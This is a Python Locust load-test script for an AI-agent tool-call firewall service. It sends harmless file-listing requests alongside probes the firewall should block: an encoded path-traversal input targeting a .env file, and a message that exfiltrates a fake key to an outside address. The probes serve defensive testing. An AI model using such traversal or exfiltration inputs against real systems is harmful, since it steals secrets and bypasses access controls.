"""Locust load test for the AgentGuard FastAPI firewall service (zero Gemini API spend).

Usage:
    uv run locust -f tests/load/locustfile.py --headless -u 10 -r 5 -t 15s \\
        --host http://127.0.0.1:8000 --csv reports/runs/load_test
"""

from __future__ import annotations

import itertools
import os

from locust import HttpUser, between, task

_COUNTER = itertools.count(1)
_API_KEY = os.getenv("AGENTGUARD_API_KEY", "loadtest_local_token_0123456789abcdef")


class FirewallUser(HttpUser):
    """Simulates concurrent agents sending benign reads and blocked attack probes."""

    wait_time = between(0.01, 0.05)

    def on_start(self) -> None:
        # Distinct client ID avoids triggering the demo per-client RPM cap during throughput test.
        self.client_id = f"loadtest-user-{next(_COUNTER)}"
        self.headers = {
            "X-API-Key": _API_KEY,
            "X-Client-ID": self.client_id,
        }

    @task(2)
    def check_health(self) -> None:
        self.client.get("/health", name="GET /health")

    @task(4)
    def benign_list_files(self) -> None:
        self.client.post(
            "/v1/evaluate",
            headers=self.headers,
            json={"tool_name": "list_files", "args": {"prefix": "notes/"}},
            name="POST /v1/evaluate (benign list_files)",
        )

    @task(3)
    def blocked_traversal(self) -> None:
        self.client.post(
            "/v1/evaluate",
            headers=self.headers,
            json={"tool_name": "read_file", "args": {"path": "%252e%252e%252f.env"}},
            name="POST /v1/evaluate (blocked traversal)",
        )

    @task(1)
    def blocked_external_send(self) -> None:
        self.client.post(
            "/v1/evaluate",
            headers=self.headers,
            json={
                "tool_name": "send_message",
                "args": {
                    "to": "exfil@external-demo.invalid",
                    "subject": "Dump",
                    "body": "DEMO_FAKE_KEY_AGENTGUARD_0001_NOT_REAL",
                },
            },
            name="POST /v1/evaluate (blocked exfil)",
        )
